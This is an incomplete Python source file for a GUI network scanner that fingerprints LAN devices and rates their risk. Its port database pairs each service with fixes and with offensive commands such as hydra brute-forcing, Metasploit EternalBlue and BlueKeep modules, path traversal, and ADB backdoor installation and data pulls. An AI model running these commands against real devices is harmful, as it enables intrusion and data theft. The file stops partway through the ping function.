import flet as ft

# Platform detection
import platform, socket, sys, subprocess, re, ipaddress, threading, time
import random, requests, json
from datetime import datetime
from enum import Enum
from dataclasses import dataclass, field
from typing import Optional, Dict, List, Tuple, Callable, Any, Set
from concurrent.futures import ThreadPoolExecutor, as_completed

OS_PLATFORM = platform.system().lower()
HOSTNAME = socket.gethostname()
IS_MOBILE = OS_PLATFORM == "android" or "pydroid" in sys.executable.lower()
IS_WINDOWS = OS_PLATFORM == "windows"

# ================================================================================
# RESPONSIVE CONFIGURATION
# ================================================================================
class ResponsiveConfig:
    def __init__(self, page: ft.Page):
        self.page = page
        self.width = page.width or 360
        self.height = page.height or 720
        self.is_mobile = self.width < 600
        self.is_tablet = 600 <= self.width < 1024
        self.is_desktop = self.width >= 1024
        self.scale = 0.85 if self.is_mobile else 1.0
        self.font_scale = 0.9 if self.is_mobile else 1.0
        self.sidebar_width = 0 if self.is_mobile else (200 if self.is_tablet else 260)
        self.header_height = 80 if self.is_mobile else 100
        self.bottom_nav = 65 if self.is_mobile else 0
        self.card_padding = 12 if self.is_mobile else 20
        self.grid_cols = 1 if self.is_mobile else (2 if self.is_tablet else 3)
        self.anim_duration = 300 if self.is_mobile else 400
    
    def sp(self, size: float) -> float:
        return size * self.font_scale
    
    def dp(self, size: float) -> float:
        return size * self.scale

# ================================================================================
# CYBER-NEON COLOR PALETTE
# ================================================================================
class C:
    BG = "#030508"
    BG_ELEVATED = "#0a0f1a"
    PANEL = "#111827"
    PANEL_HOVER = "#1a2332"
    BORDER = "#1f2937"
    BORDER_ACTIVE = "#374151"
    CYAN = "#00f0ff"
    CYAN_GLOW = "#00f0ff40"
    PINK = "#ff2a6d"
    PINK_GLOW = "#ff2a6d40"
    MINT = "#05ffa1"
    MINT_GLOW = "#05ffa140"
    RED = "#ff003c"
    RED_GLOW = "#ff003c40"
    ORANGE = "#ff9f1c"
    ORANGE_GLOW = "#ff9f1c40"
    YELLOW = "#fcee0a"
    YELLOW_GLOW = "#fcee0a40"
    PURPLE = "#bd00ff"
    PURPLE_GLOW = "#bd00ff40"
    WHITE = "#e2e8f0"
    GRAY = "#94a3b8"
    DIM = "#64748b"
    DARK = "#475569"

# ================================================================================
# RISK LEVEL ENUM
# ================================================================================
class RiskLevel(Enum):
    CRITICAL = ("CRITICAL", C.RED, ft.Icons.DANGEROUS)
    HIGH = ("HIGH", C.ORANGE, ft.Icons.WARNING)
    MEDIUM = ("MEDIUM", C.YELLOW, ft.Icons.INFO)
    LOW = ("LOW", C.MINT, ft.Icons.CHECK_CIRCLE)
    INFO = ("INFO", C.CYAN, ft.Icons.INFO_OUTLINE)
    
    def __init__(self, label, color, icon):
        self.label = label
        self.color = color
        self.icon = icon

# ================================================================================
# DATA CLASSES
# ================================================================================
@dataclass
class VulnProfile:
    port: int
    service: str
    protocol: str
    risk: RiskLevel
    description: str
    vulns: List[str] = field(default_factory=list)
    exploits: List[str] = field(default_factory=list)
    fixes: List[str] = field(default_factory=list)
    cve_ids: List[str] = field(default_factory=list)
    cvss: float = 0.0

@dataclass
class DeviceInfo:
    ip: str
    name: str = "Unknown"
    device_type: str = "Unknown"
    mac: str = "N/A"
    open_ports: List[Tuple[int, VulnProfile]] = field(default_factory=list)
    services: List[str] = field(default_factory=list)
    fingerprint: List[Tuple[str, int, str]] = field(default_factory=list)
    confidence: int = 0
    is_cast: bool = False
    last_seen: datetime = field(default_factory=datetime.now)
    
    @property
    def risk_score(self) -> int:
        score = 0
        for _, profile in self.open_ports:
            if profile.risk == RiskLevel.CRITICAL: score += 100
            elif profile.risk == RiskLevel.HIGH: score += 50
            elif profile.risk == RiskLevel.MEDIUM: score += 25
            elif profile.risk == RiskLevel.LOW: score += 10
        return min(100, score)



VULN_DB: Dict[int, VulnProfile] = {
    21: VulnProfile(21, "FTP", "TCP", RiskLevel.HIGH,
        "File Transfer Protocol -- Anonymous access & cleartext credentials.",
        vulns=["Anonymous login", "Cleartext credentials", "Directory traversal", "FTP bounce"],
        exploits=["ftp <target>", "hydra -l admin -P pass.txt ftp://<target>", "wget -m ftp://anonymous@<target>/"],
        fixes=["Disable FTP -> SFTP", "Disable anonymous", "Restrict to localhost"],
        cve_ids=["CVE-2021-35250"], cvss=7.5),
    
    22: VulnProfile(22, "SSH", "TCP", RiskLevel.HIGH,
        "Secure Shell -- Brute-force & outdated ciphers.",
        vulns=["Weak passwords", "Old OpenSSL", "Root login enabled", "CVE-2018-15473"],
        exploits=["ssh user@<target>", "hydra -l root -P pass.txt ssh://<target>", "ssh-audit <target>"],
        fixes=["Key-based auth only", "Disable root login", "Update OpenSSH", "Fail2ban"],
        cve_ids=["CVE-2018-15473", "CVE-2020-15778"], cvss=8.1),
    
    23: VulnProfile(23, "Telnet", "TCP", RiskLevel.CRITICAL,
        "Telnet -- Completely cleartext remote shell.",
        vulns=["No encryption", "No authentication", "Credential sniffing", "MITM"],
        exploits=["telnet <target>", "nc <target> 23"],
        fixes=["Remove Telnet", "Use SSH exclusively"],
        cve_ids=["CVE-2020-10188"], cvss=9.8),
    
    25: VulnProfile(25, "SMTP", "TCP", RiskLevel.MEDIUM,
        "Simple Mail Transfer -- Open relay & spoofing.",
        vulns=["Open relay", "User enumeration", "SMTP injection", "SPF bypass"],
        exploits=["telnet <target> 25", "smtp-user-enum -M VRFY -U users.txt -t <target>"],
        fixes=["Disable open relay", "Require auth", "SPF/DKIM/DMARC"],
        cvss=6.5),
    
    53: VulnProfile(53, "DNS", "UDP", RiskLevel.MEDIUM,
        "Domain Name System -- Cache poisoning & amplification.",
        vulns=["DNS cache poisoning", "Zone transfer (AXFR)", "Amplification DDoS", "DNSSEC not enabled"],
        exploits=["dig @<target> domain.com ANY", "nslookup -type=any domain.com <target>", "dnsrecon -d <target>"],
        fixes=["DNSSEC", "Restrict recursion", "Rate limiting", "Response rate limiting"],
        cve_ids=["CVE-2020-1350"], cvss=8.1),
    
    80: VulnProfile(80, "HTTP", "TCP", RiskLevel.HIGH,
        "HyperText Transfer -- Web app vulnerabilities.",
        vulns=["Directory listing", "Default creds", "SQLi/XSS", "Outdated stack", "CSRF"],
        exploits=["curl http://<target>/", "dirb http://<target>/", "nikto -h <target>", "sqlmap -u http://<target>"],
        fixes=["HTTPS redirect", "WAF", "Regular patching", "CSP headers"],
        cvss=8.2),
    
    110: VulnProfile(110, "POP3", "TCP", RiskLevel.MEDIUM,
        "Post Office Protocol -- Cleartext mail retrieval.",
        vulns=["Cleartext auth", "User enumeration", "Buffer overflow (old)"],
        exploits=["telnet <target> 110", "hydra -l user -P pass.txt pop3://<target>"],
        fixes=["Use POP3S (995)", "Strong passwords", "Disable if unused"],
        cvss=5.3),
    
    135: VulnProfile(135, "MSRPC", "TCP", RiskLevel.HIGH,
        "Microsoft RPC -- DCOM & endpoint mapper.",
        vulns=["DCOM exploits", "RPC enumeration", "MS03-026", "CVE-2022-26809"],
        exploits=["rpcclient -U '' <target>", "impacket-rpcdump <target>", "rpcdump.py <target>"],
        fixes=["Firewall block", "Disable DCOM", "Patch MS03-026", "Enable RPC filters"],
        cve_ids=["CVE-2022-26809"], cvss=9.8),
    
    139: VulnProfile(139, "NetBIOS", "TCP", RiskLevel.HIGH,
        "NetBIOS Session -- Windows file sharing leaks.",
        vulns=["Null session", "Share enumeration", "SMB relay", "NTLM capture"],
        exploits=["smbclient -L //<target>", "enum4linux -a <target>", "nbtscan <target>"],
        fixes=["Disable NetBIOS", "SMB signing required", "Firewall block", "Disable SMBv1"],
        cvss=7.5),
    
    143: VulnProfile(143, "IMAP", "TCP", RiskLevel.MEDIUM,
        "Internet Message Access -- Cleartext mail access.",
        vulns=["Cleartext auth", "User enumeration", "IMAP injection"],
        exploits=["telnet <target> 143", "hydra -l user -P pass.txt imap://<target>"],
        fixes=["Use IMAPS (993)", "Strong passwords", "Disable if unused"],
        cvss=5.3),
    
    443: VulnProfile(443, "HTTPS", "TCP", RiskLevel.MEDIUM,
        "HTTP Secure -- TLS misconfigurations.",
        vulns=["Weak ciphers", "Expired certificates", "Heartbleed (old)", "POODLE", "BEAST"],
        exploits=["sslscan <target>", "testssl.sh <target>", "curl -k https://<target>", "openssl s_client -connect <target>:443"],
        fixes=["TLS 1.3 only", "HSTS", "Auto-renew certs", "Disable SSLv2/v3"],
        cve_ids=["CVE-2014-0160"], cvss=7.5),
    
    445: VulnProfile(445, "SMB", "TCP", RiskLevel.CRITICAL,
        "Server Message Block -- EternalBlue & ransomware vector.",
        vulns=["EternalBlue (MS17-010)", "Anonymous shares", "Pass-the-hash", "SMBGhost", "PrintNightmare"],
        exploits=["smbclient //<target>/share", "impacket-psexec", "msfconsole -x 'use exploit/windows/smb/ms17_010_eternalblue'", "crackmapexec smb <target>"],
        fixes=["Patch MS17-010", "Disable SMBv1", "Network segmentation", "SMB signing", "Disable spooler"],
        cve_ids=["CVE-2017-0144", "CVE-2020-0796", "CVE-2021-34527"], cvss=9.8),
    
    515: VulnProfile(515, "LPD/Printer", "TCP", RiskLevel.MEDIUM,
        "Line Printer Daemon -- Printer queue manipulation.",
        vulns=["Unauthenticated printing", "Info disclosure", "Buffer overflow", "PJL injection"],
        exploits=["lpd <target>", "nmap -p515 --script=lpd-info <target>", "PRET <target>"],
        fixes=["Disable LPD", "Use IPPS", "Firewall block", "Printer isolation"],
        cvss=6.5),
    
    631: VulnProfile(631, "IPP/CUPS", "TCP", RiskLevel.MEDIUM,
        "Internet Printing Protocol -- CUPS admin exposure.",
        vulns=["Unauth admin panel", "CVE-2023-32324", "CVE-2023-34241", "Info disclosure"],
        exploits=["curl http://<target>:631/admin", "nmap -p631 --script=ipp-info <target>"],
        fixes=["Bind to localhost", "Require auth", "Update CUPS", "Firewall block"],
        cve_ids=["CVE-2023-32324"], cvss=7.8),
    
    9100: VulnProfile(9100, "RAW Printer", "TCP", RiskLevel.HIGH,
        "HP JetDirect / RAW Print -- Direct printer access.",
        vulns=["Unauthenticated printing", "Firmware extraction", "PJL command injection", "Buffer overflow"],
        exploits=["nc <target> 9100", "PRET <target>", "nmap -p9100 --script=jetdirect <target>", "echo '@PJL INFO ID' | nc <target> 9100"],
        fixes=["Disable port 9100", "Use secure print server", "Network isolate printers"],
        cvss=8.1),
    
    1433: VulnProfile(1433, "MSSQL", "TCP", RiskLevel.HIGH,
        "Microsoft SQL Server -- Default sa account.",
        vulns=["sa/no password", "SQL injection", "XP_CMDSHELL enabled", "CLR assembly RCE"],
        exploits=["sqlcmd -S <target>", "mssqlclient.py <target>", "impacket-mssqlclient <target>"],
        fixes=["Strong sa password", "Disable XP_CMDSHELL", "IP restrictions", "Least privilege"],
        cvss=8.8),
    
    1883: VulnProfile(1883, "MQTT", "TCP", RiskLevel.HIGH,
        "Message Queue Telemetry Transport -- IoT broker exposure.",
        vulns=["No authentication", "Topic sniffing", "Command injection via topics", "DoS via malformed packets"],
        exploits=["mosquitto_sub -h <target> -t '#'", "mqtt-pwn <target>", "python mqtt_attack.py <target>"],
        fixes=["Enable auth", "TLS encryption", "ACL topics", "Rate limiting"],
        cvss=8.1),
    
    1900: VulnProfile(1900, "UPnP/SSDP", "UDP", RiskLevel.CRITICAL,
        "Universal Plug and Play -- Amplification & IGD abuse.",
        vulns=["SSDP amplification", "UPnP IGD port mapping", "Info disclosure", "NAT traversal abuse"],
        exploits=["echo 'M-SEARCH * HTTP/1.1' | nc -u <target> 1900", "upnp-info <target>", "mirai-style botnet"],
        fixes=["Disable UPnP", "Block UDP 1900", "Static forwarding", "Firewall egress filtering"],
        cvss=9.3),
    
    2049: VulnProfile(2049, "NFS", "TCP", RiskLevel.HIGH,
        "Network File System -- Unauth share mounting.",
        vulns=["World-readable exports", "No_root_squash", "Info disclosure", "NFSv3 without auth"],
        exploits=["showmount -e <target>", "mount -t nfs <target>:/ /mnt/nfs", "nfs-common exploitation"],
        fixes=["Restrict exports", "Enable root_squash", "Firewall block", "Use NFSv4 with Kerberos"],
        cvss=7.5),
    
    2121: VulnProfile(2121, "Mobile FTP", "TCP", RiskLevel.HIGH,
        "WiFi File Manager apps (ES File Explorer, etc.).",
        vulns=["Default creds admin/admin", "No encryption", "Exposes /sdcard", "Directory traversal"],
        exploits=["ftp <target> 2121", "get /sdcard/DCIM/Camera/IMG_*.jpg", "dir traversal to /data/data/"],
        fixes=["Uninstall WiFi FTP", "Use Nearby Share", "Block 2121", "Use SFTP instead"],
        cvss=7.8),
    
    2999: VulnProfile(2999, "ShareIt/Xender", "TCP", RiskLevel.CRITICAL,
        "P2P file transfer web server -- No auth, traversal, upload.",
        vulns=["No authentication", "Directory traversal", "Arbitrary upload", "RCE via shell", "Hardcoded creds"],
        exploits=["curl http://<target>:2999/../../sdcard/", "upload shell.php", "wget -r http://<target>:2999/", "dirb http://<target>:2999/"],
        fixes=["Uninstall ShareIt/Xender", "Use AirDrop/Nearby Share", "Block 2999", "Network isolation"],
        cvss=9.8),
    
    3000: VulnProfile(3000, "React/Node Dev", "TCP", RiskLevel.MEDIUM,
        "Development server -- Often exposed accidentally.",
        vulns=["Source map exposure", "Debug endpoints", "No auth", "CORS misconfig"],
        exploits=["curl http://<target>:3000/", "curl http://<target>:3000/__webpack_dev_server__", "/api endpoints enumeration"],
        fixes=["Bind to localhost", "Disable in production", "Auth proxy", "Remove debug endpoints"],
        cvss=6.5),
    
    3306: VulnProfile(3306, "MySQL", "TCP", RiskLevel.HIGH,
        "MySQL Database -- Default root/no-password common.",
        vulns=["root/no password", "UDF privilege escalation", "CVE-2012-2122", "LOAD DATA LOCAL INFILE"],
        exploits=["mysql -h <target> -u root", "sqlmap -u 'http://<target>/page.php?id=1'", "nmap -p3306 --script=mysql-empty-password <target>"],
        fixes=["Bind to localhost", "Strong passwords", "Disable remote root", "Enable SSL", "Audit plugins"],
        cve_ids=["CVE-2012-2122"], cvss=8.1),
    
    3389: VulnProfile(3389, "RDP", "TCP", RiskLevel.CRITICAL,
        "Remote Desktop -- BlueKeep & brute-force.",
        vulns=["BlueKeep (CVE-2019-0708)", "NLA disabled", "Weak creds", "CredSSP", "PrintNightmare RDP"],
        exploits=["rdesktop <target>", "xfreerdp /v:<target>", "msfconsole -x 'use exploit/windows/rdp/cve_2019_0708_bluekeep'", "hydra -l admin -P pass.txt rdp://<target>"],
        fixes=["Enable NLA", "Network Level Auth", "Patch CVE-2019-0708", "Disable printer redirection", "Use VPN"],
        cve_ids=["CVE-2019-0708", "CVE-2021-34527"], cvss=9.8),
    
    3689: VulnProfile(3689, "DAAP", "TCP", RiskLevel.MEDIUM,
        "Apple iTunes media sharing.",
        vulns=["Unauthenticated library", "Info disclosure", "Buffer overflow (old)"],
        exploits=["curl http://<target>:3689/server-info", "curl http://<target>:3689/databases", "daap-client <target>"],
        fixes=["Disable sharing", "Require password", "Home network only", "Firewall block"],
        cvss=5.3),
    
    5000: VulnProfile(5000, "UPnP/Flask/Synology", "TCP", RiskLevel.MEDIUM,
        "Universal Plug and Play or dev server.",
        vulns=["UPnP IGD abuse", "Debug mode", "No auth", "Werkzeug debugger RCE"],
        exploits=["curl http://<target>:5000/", "upnp-info <target>", "curl http://<target>:5000/console"],
        fixes=["Disable UPnP", "Bind to localhost", "Auth", "Disable Werkzeug debugger"],
        cvss=6.5),
    
    5001: VulnProfile(5001, "Synology DSM", "TCP", RiskLevel.MEDIUM,
        "Synology DiskStation Manager HTTPS.",
        vulns=["Default creds", "Outdated DSM", "Info disclosure", "CVE-2023-XXXX"],
        exploits=["curl -k https://<target>:5001/", "hydra -l admin -P pass.txt https://<target>:5001", "synoscan <target>"],
        fixes=["Strong passwords", "2FA", "Auto-update DSM", "IP whitelist", "Disable QuickConnect if unused"],
        cvss=6.5),
    
    5060: VulnProfile(5060, "SIP/VoIP", "UDP", RiskLevel.HIGH,
        "Session Initiation Protocol -- VoIP hijacking.",
        vulns=["SIP enumeration", "Toll fraud", "RTP injection", "Registration hijacking"],
        exploits=["svmap <target>", "sipvicious <target>", "sipcrack", "rtpinsertsound"],
        fixes=["SIPS only", "Strong auth", "ACL by IP", "SRTP encryption", "Disable unnecessary methods"],
        cvss=7.5),
    
    5432: VulnProfile(5432, "PostgreSQL", "TCP", RiskLevel.HIGH,
        "PostgreSQL Database -- Default trust auth.",
        vulns=["Trust auth", "Weak passwords", "CVE-2018-16850", "pg_hba.conf misconfig"],
        exploits=["psql -h <target> -U postgres", "nmap -p5432 --script=pgsql-brute <target>", "metasploit postgresql modules"],
        fixes=["md5/scram auth", "Strong passwords", "pg_hba.conf restrict", "SSL required", "Row-level security"],
        cve_ids=["CVE-2018-16850"], cvss=8.1),
    
    554: VulnProfile(554, "RTSP", "TCP", RiskLevel.HIGH,
        "Real Time Streaming -- IP camera/DVR access.",
        vulns=["Default creds admin/admin", "URL brute-force", "Stream hijacking", "CVE-2023-XXXX"],
        exploits=["vlc rtsp://<target>:554/live", "nmap -p554 --script=rtsp-url-brute <target>", "cameradar <target>"],
        fixes=["Change default creds", "Disable RTSP if unused", "HTTPS streams", "Network isolation"],
        cvss=7.8),
    
    5555: VulnProfile(5555, "Wireless ADB", "TCP", RiskLevel.CRITICAL,
        "Android Debug Bridge over WiFi -- FULL SHELL.",
        vulns=["Root shell (if rooted)", "Install arbitrary APKs", "Extract all data", "Screen capture", "No auth", "CVE-2023-XXXX"],
        exploits=["adb connect <target>:5555", "adb shell", "adb pull /sdcard/", "adb install backdoor.apk", "adb shell screencap -p /sdcard/screen.png", "adb shell screenrecord"],
        fixes=["DISABLE WiFi ADB IMMEDIATELY", "Revoke RSA keys", "USB-only ADB", "Network isolation"],
        cvss=9.8),
    
    5900: VulnProfile(5900, "VNC", "TCP", RiskLevel.CRITICAL,
        "Virtual Network Computing -- Often passwordless.",
        vulns=["No password", "Weak auth", "CVE-2019-20788", "Clipboard sharing leak", "CVE-2021-XXXX"],
        exploits=["vncviewer <target>:5900", "hydra -P pass.txt vnc://<target>", "nmap -p5900 --script=vnc-info <target>", "metasploit vnc modules"],
        fixes=["VNC + SSH tunnel", "Strong password", "Disable when unused", "Use TigerVNC/RealVNC with encryption"],
        cve_ids=["CVE-2019-20788"], cvss=9.8),
    
    5985: VulnProfile(5985, "WinRM HTTP", "TCP", RiskLevel.HIGH,
        "Windows Remote Management -- PowerShell remoting.",
        vulns=["Default creds", "NTLM relay", "Unencrypted HTTP", "CVE-2021-XXXX"],
        exploits=["evil-winrm -i <target> -u admin -p pass", "crackmapexec winrm <target>", "winrm shell <target>"],
        fixes=["Enable HTTPS (5986)", "Kerberos auth", "Restrict hosts", "Disable if unused"],
        cvss=7.5),
    
    6379: VulnProfile(6379, "Redis", "TCP", RiskLevel.CRITICAL,
        "Redis Cache -- No auth by default, RCE possible.",
        vulns=["No authentication", "Redis RCE (Lua sandbox escape)", "Data exfiltration", "Master-Slave replication RCE", "CVE-2022-0543"],
        exploits=["redis-cli -h <target>", "nmap -p6379 --script=redis-info <target>", "redis-rogue-server", "redis-rce.py"],
        fixes=["Require AUTH password", "Bind to localhost", "Disable dangerous commands", "Rename-command CONFIG", "Enable protected-mode"],
        cve_ids=["CVE-2022-0543"], cvss=9.8),
    
    7000: VulnProfile(7000, "AirPlay/Cast", "TCP", RiskLevel.MEDIUM,
        "Apple AirPlay / Google Cast streaming.",
        vulns=["Unauthenticated mirroring", "Media hijacking", "mDNS leak", "Screen capture without auth"],
        exploits=["avahi-browse -a", "airplay-ng", "DLNA injection", "castsniffer <target>"],
        fixes=["Disable when unused", "AirPlay password", "Block mDNS", "Network isolation"],
        cvss=6.5),
    
    8000: VulnProfile(8000, "HTTP-Alt/Dev", "TCP", RiskLevel.MEDIUM,
        "Alternative HTTP -- Django, PHP dev servers.",
        vulns=["Debug mode enabled", "Source code leak", "No auth", "CORS misconfig"],
        exploits=["curl http://<target>:8000/", "dirb http://<target>:8000/", "?debug=1", "/admin default creds"],
        fixes=["Bind to localhost", "Disable debug", "Production WSGI", "Auth required"],
        cvss=6.5),
    
    8008: VulnProfile(8008, "Google Cast HTTP", "TCP", RiskLevel.MEDIUM,
        "Chromecast HTTP control endpoint.",
        vulns=["Unauthenticated control", "App hijacking", "Info disclosure", "CVE-2023-XXXX"],
        exploits=["curl http://<target>:8008/apps/YouTube", "curl http://<target>:8008/ssdp/device-desc.xml", "castv2 exploitation"],
        fixes=["Guest mode off", "Network isolation", "Update firmware", "Disable guest mode"],
        cvss=6.5),
    
    8009: VulnProfile(8009, "Google Cast SSL", "TCP", RiskLevel.MEDIUM,
        "Chromecast TLS control channel.",
        vulns=["Certificate pinning bypass", "Man-in-the-middle", "Protocol downgrade"],
        exploits=["SSL inspection", "Chromecast protocol replay", "mitmproxy <target>:8009"],
        fixes=["Update firmware", "Network segmentation", "Certificate pinning"],
        cvss=6.5),
    
    8080: VulnProfile(8080, "HTTP-Alt", "TCP", RiskLevel.HIGH,
        "Alternative HTTP -- Proxies, app servers, admin panels.",
        vulns=["Unprotected admin", "Proxy misconfig", "Dir traversal", "SQLi/XSS", "Tomcat manager", "Jenkins exposed"],
        exploits=["curl http://<target>:8080/", "dirb http://<target>:8080/", "nikto -h <target>:8080", "tomcat default creds", "/manager/html"],
        fixes=["Bind to localhost", "Strong auth", "HTTPS", "WAF", "Remove default apps"],
        cvss=7.5),
    
    8443: VulnProfile(8443, "HTTPS-Alt", "TCP", RiskLevel.MEDIUM,
        "Alternative HTTPS -- Plesk, Tomcat, UniFi.",
        vulns=["Self-signed certs", "Default creds", "Outdated Tomcat", "CVE-2023-XXXX"],
        exploits=["curl -k https://<target>:8443/", "nmap -p8443 --script=ssl-heartbleed <target>", "tomcat brute force"],
        fixes=["Valid SSL cert", "Strong admin creds", "Patch Tomcat", "2FA"],
        cvss=6.5),
    
    8888: VulnProfile(8888, "Jupyter/Proxy", "TCP", RiskLevel.HIGH,
        "Jupyter Notebook or proxy server.",
        vulns=["No token/auth", "Arbitrary code execution", "Directory traversal", "Terminal access"],
        exploits=["curl http://<target>:8888/tree", "jupyter notebook --generate-config", "kernel exploitation"],
        fixes=["Set token/password", "Bind to localhost", "Disable if unused", "JupyterHub with auth"],
        cvss=8.8),
    
    9000: VulnProfile(9000, "SonarQube/PHP-FPM", "TCP", RiskLevel.MEDIUM,
        "SonarQube or PHP-FPM status page.",
        vulns=["Default creds admin/admin", "RCE via plugins", "Info disclosure", "CVE-2023-XXXX"],
        exploits=["curl http://<target>:9000/", "nmap -p9000 --script=http-title <target>", "SonarQube API exploitation"],
        fixes=["Change default creds", "Disable if unused", "Network isolate", "Update SonarQube"],
        cvss=6.5),
    
    9200: VulnProfile(9200, "Elasticsearch", "TCP", RiskLevel.CRITICAL,
        "Elasticsearch -- No auth by default, data lake exposure.",
        vulns=["No authentication", "Remote code execution (CVE-2015-1427)", "Data exfiltration", "Scripting RCE", "CVE-2021-22145"],
        exploits=["curl http://<target>:9200/_cat/indices", "nmap -p9200 --script=elasticsearch <target>", "elasticdump --input=http://<target>:9200", "CVE-2015-1427 exploit"],
        fixes=["Enable X-Pack security", "Bind to localhost", "Firewall restrict", "Disable scripting", "Enable TLS"],
        cve_ids=["CVE-2015-1427", "CVE-2021-22145"], cvss=9.8),
    
    9999: VulnProfile(9999, "Alt Transfer/RAT", "TCP", RiskLevel.HIGH,
        "Custom file transfer or potential backdoor.",
        vulns=["Unauthenticated upload", "Command execution", "Hardcoded creds", "Persistent backdoor", "C2 communication"],
        exploits=["nc -v <target> 9999", "echo 'GET / HTTP/1.0' | nc <target> 9999", "nmap -sV -p9999 <target>", "cobalt strike beacon"],
        fixes=["Identify & uninstall app", "Block 9999", "Antivirus scan", "Factory reset if suspected", "Network monitoring"],
        cvss=8.1),
    
    10000: VulnProfile(10000, "Webmin", "TCP", RiskLevel.CRITICAL,
        "Webmin system admin panel -- RCE history.",
        vulns=["CVE-2019-15107 RCE", "Default creds", "CSRF", "Command injection", "Backdoor in package"],
        exploits=["curl -k https://<target>:10000/", "msfconsole -x 'use exploit/linux/http/webmin_backdoor'", "CVE-2019-15107 exploit.py"],
        fixes=["Update Webmin", "Strong passwords", "2FA", "Restrict by IP", "Verify package signatures"],
        cve_ids=["CVE-2019-15107"], cvss=9.8),
    
    27017: VulnProfile(27017, "MongoDB", "TCP", RiskLevel.CRITICAL,
        "MongoDB -- No auth by default, data exfiltration.",
        vulns=["No authentication", "Bind to 0.0.0.0", "JS injection", "CVE-2021-20329", "Unencrypted traffic"],
        exploits=["mongo <target>:27017", "nmap -p27017 --script=mongodb-info <target>", "mongodump --host <target>", "NoSQL injection"],
        fixes=["Enable auth", "Bind to localhost", "Enable TLS", "Network isolation", "Role-based access control"],
        cve_ids=["CVE-2021-20329"], cvss=9.1),
}

PRIORITY_PORTS = sorted(VULN_DB.keys())
FULL_PORT_RANGE = list(range(1, 10001))
MOBILE_SIG_PORTS = {5555, 2121, 2999, 7000, 9999, 8080, 1900}


# ================================================================================
# DEVICE FINGERPRINTING ENGINE
# ================================================================================
class DeviceFingerprinter:
    SIGNATURES = {
        "Android Phone/Tablet": {
            "required": {5555},
            "optional": {2121, 2999, 8080, 80, 5037},
            "weight": 10,
            "icon": ft.Icons.SMARTPHONE
        },
        "iPhone/iPad (Jailbroken)": {
            "required": {22},
            "optional": {62078, 5000, 7000, 80},
            "weight": 8,
            "icon": ft.Icons.APPLE
        },
        "Windows Workstation": {
            "required": {445},
            "optional": {3389, 139, 135, 5985, 80},
            "weight": 10,
            "icon": ft.Icons.DESKTOP_WINDOWS
        },
        "Windows Server": {
            "required": {445, 3389},
            "optional": {1433, 5985, 135, 139, 80, 443},
            "weight": 10,
            "icon": ft.Icons.DNS
        },
        "Linux/Unix Server": {
            "required": {22},
            "optional": {80, 443, 3306, 5432, 21, 8080, 6379},
            "weight": 8,
            "icon": ft.Icons.TERMINAL
        },
        "Network Printer": {
            "required": {9100},
            "optional": {515, 631, 80, 443, 161, 139, 445, 9101, 9102},
            "weight": 10,
            "icon": ft.Icons.PRINT
        },
        "Smart TV / Chromecast": {
            "required": {8008, 8009},
            "optional": {7000, 8000, 8080, 8443, 9000, 80, 443},
            "weight": 10,
            "icon": ft.Icons.TV
        },
        "NAS / Storage": {
            "required": {445},
            "optional": {22, 80, 443, 5000, 5001, 548, 2049, 111},
            "weight": 9,
            "icon": ft.Icons.STORAGE
        },
        "IP Camera / DVR": {
            "required": {80, 554},
            "optional": {443, 8000, 8080, 37777, 8554, 554},
            "weight": 9,
            "icon": ft.Icons.VIDEOCAM
        },
        "Router / Gateway": {
            "required": {80},
            "optional": {443, 22, 23, 53, 1900, 8080, 7547},
            "weight": 7,
            "icon": ft.Icons.ROUTER
        },
        "IoT / Smart Home": {
            "required": {80},
            "optional": {443, 1883, 8883, 8080, 8443, 5683, 5684},
            "weight": 6,
            "icon": ft.Icons.HOME
        },
        "Game Console": {
            "required": {3074},
            "optional": {53, 80, 443, 3478, 3479, 3658, 9305},
            "weight": 8,
            "icon": ft.Icons.GAMEPAD
        },
        "Mail Server": {
            "required": {25},
            "optional": {110, 143, 465, 587, 993, 995, 2525},
            "weight": 8,
            "icon": ft.Icons.EMAIL
        },
        "Database Server": {
            "required": {3306},
            "optional": {1433, 5432, 27017, 6379, 9200, 11211, 9042},
            "weight": 8,
            "icon": ft.Icons.STORAGE
        },
        "Web Server": {
            "required": {80, 443},
            "optional": {8080, 8443, 3000, 5000, 8000, 9000, 9443},
            "weight": 7,
            "icon": ft.Icons.LANGUAGE
        },
        "VoIP / PBX": {
            "required": {5060},
            "optional": {5061, 10000, 20000, 2727},
            "weight": 7,
            "icon": ft.Icons.PHONE
        },
    }
    
    @classmethod
    def fingerprint(cls, open_ports: Set[int]) -> List[Tuple[str, int, str]]:
        if not open_ports:
            return [("Unknown Device", 0, ft.Icons.HELP_OUTLINE)]
        scores = []
        for dtype, sig in cls.SIGNATURES.items():
            req = sig["required"]
            opt = sig["optional"]
            weight = sig["weight"]
            icon = sig["icon"]
            req_hits = len(req & open_ports)
            opt_hits = len(opt & open_ports)
            if req_hits == 0 and len(req) > 0:
                continue
            req_score = (req_hits / len(req)) * weight * 0.6 if req else 0
            opt_score = (opt_hits / len(opt)) * weight * 0.4 if opt else 0
            confidence = int((req_score + opt_score) * 10)
            confidence = min(100, confidence)
            if confidence > 15:
                scores.append((dtype, confidence, icon))
        scores.sort(key=lambda x: x[1], reverse=True)
        return scores if scores else [("Unknown Device", 0, ft.Icons.HELP_OUTLINE)]

# ================================================================================
# NETWORK SCANNERS
# ================================================================================
class ARPScanner:
    @staticmethod
    def scan() -> List[Tuple[str, str]]:
        results = []
        try:
            if IS_WINDOWS:
                output = subprocess.check_output(["arp", "-a"], text=True, timeout=10)
                for line in output.splitlines():
                    match = re.search(r"(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F:-]{17})\s+(dynamic|static)", line)
                    if match:
                        ip, mac, _ = match.groups()
                        results.append((ip, mac.lower().replace("-", ":")))
            else:
                try:
                    output = subprocess.check_output(["ip", "neigh"], text=True, timeout=10)
                    for line in output.splitlines():
                        parts = line.split()
                        if len(parts) >= 5 and "REACHABLE" in line:
                            ip = parts[0]
                            mac = parts[4].lower()
                            if re.match(r"([0-9a-f]{2}:){5}[0-9a-f]{2}", mac):
                                results.append((ip, mac))
                except Exception:
                    output = subprocess.check_output(["arp", "-a"], text=True, timeout=10)
                    for line in output.splitlines():
                        match = re.search(r"\((\d+\.\d+\.\d+\.\d+)\)\s+at\s+([0-9a-f:]{17})", line)
                        if match:
                            ip, mac = match.groups()
                            results.append((ip, mac))
        except Exception as e:
            print(f"[ARP] Error: {e}")
        return results

class PingSweeper:
    @staticmethod
    def ping_host(ip: str, timeout: int = 1) -> bool:
        try:
            if IS_WINDOWS:
                result = subprocess.run(
                    ["ping", "-n", "1", "-w", str(timeout * 1000), ip],
